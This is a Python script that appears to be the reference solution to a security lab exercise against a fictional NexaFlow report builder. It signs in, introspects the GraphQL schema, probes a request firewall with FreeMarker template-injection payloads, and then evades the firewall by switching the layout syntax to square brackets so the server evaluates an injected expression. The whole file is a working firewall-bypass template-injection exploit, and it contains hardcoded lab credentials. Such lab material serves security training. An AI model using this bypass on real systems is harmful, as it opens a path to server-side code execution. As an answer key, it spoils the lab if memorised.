#!/usr/bin/env python3
"""GQL-VH-01 Layout preview: an enum that changes the syntax. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4817 2903

--operands are the two numbers the lab page shows (they change at every reset). The report builder API's
layoutPreview fills a layout's {merge.fields} in and renders the whole layout with FreeMarker. The document
designer's request rules read every decoded string of the request and refuse FreeMarker's markers (${, #{, <#,
<@) and anything over 300 characters. Introspection shows the input's syntax enum: SQUARE_BRACKET, for layouts
from the 2019 designer, switches FreeMarker to [=expression] interpolations, which the rules do not know.
Python 3 standard library only. Exit status 0: the server computed the product; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
LEGIT = "<p>{customer.name} ({customer.account_number}), {document.title} {document.reference}</p>"
INPUT_QUERY = """{ __type(name: "LayoutPreviewInput") { inputFields { name defaultValue type { name kind ofType { name } } } }
  syntax: __type(name: "LayoutSyntax") { enumValues { name description } } }"""


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def preview(nf: NexaFlow, body: str, syntax: str = "STANDARD") -> Response:
    return nf.graphql("query L($b: String!) { layoutPreview(input: {body: $b, syntax: %s}) { syntax html } }" % syntax,
                      {"b": body})


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("layoutPreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {r.headers.get('X-Firewall-Rule') or ''} {errors[0].get('message', r.text[:200])}".strip()


def step1_schema(nf: NexaFlow) -> list[str]:
    doc = nf.graphql(INPUT_QUERY).json() or {}
    fields = ((doc.get("data") or {}).get("__type") or {}).get("inputFields") or []
    syntaxes = [v["name"] for v in (((doc.get("data") or {}).get("syntax") or {}).get("enumValues") or [])]
    print(f"[1] LayoutPreviewInput: {[f['name'] for f in fields]}; LayoutSyntax: {syntaxes}")
    if "SQUARE_BRACKET" not in syntaxes:
        raise Blocked("step 1: the layout input has no square-bracket syntax")
    legit = preview(nf, LEGIT)
    if html_of(legit) is None:
        raise Blocked(f"step 1: an ordinary layout preview failed ({problem(legit)})")
    print(f"    layoutPreview {LEGIT!r}\n    -> {html_of(legit)}")
    return syntaxes


def step2_rules(nf: NexaFlow, a: int, b: int) -> None:
    for body in (f"${{{a}*{b}}}", f"<#if {a}*{b} gt 0>x</#if>", f"$ {{{a}*{b}}}", f"[#ftl][= {a} * {b} ]"):
        r = preview(nf, body)
        print(f"[2] standard syntax {body!r}: {html_of(r) if html_of(r) is not None else problem(r)}")
    unknown = preview(nf, "{nosuch.field}")
    print(f"    an unknown merge field: {problem(unknown)}")


def step3_square_brackets(nf: NexaFlow, a: int, b: int) -> int:
    body = f"<p>[= {a} * {b} ]</p>"
    r = preview(nf, body, "SQUARE_BRACKET")
    out = html_of(r)
    print(f"[3] SQUARE_BRACKET {body!r}: {out if out is not None else problem(r)}")
    match = re.search(r"<p>(\d+)</p>", out or "")
    if not match or int(match.group(1)) != a * b:
        raise Blocked(f"step 3: the square-bracket layout was not evaluated ({out if out is not None else problem(r)})")
    return int(match.group(1))


def solve(args) -> int:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_schema(nf)
    step2_rules(nf, a, b)
    return step3_square_brackets(nf, a, b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
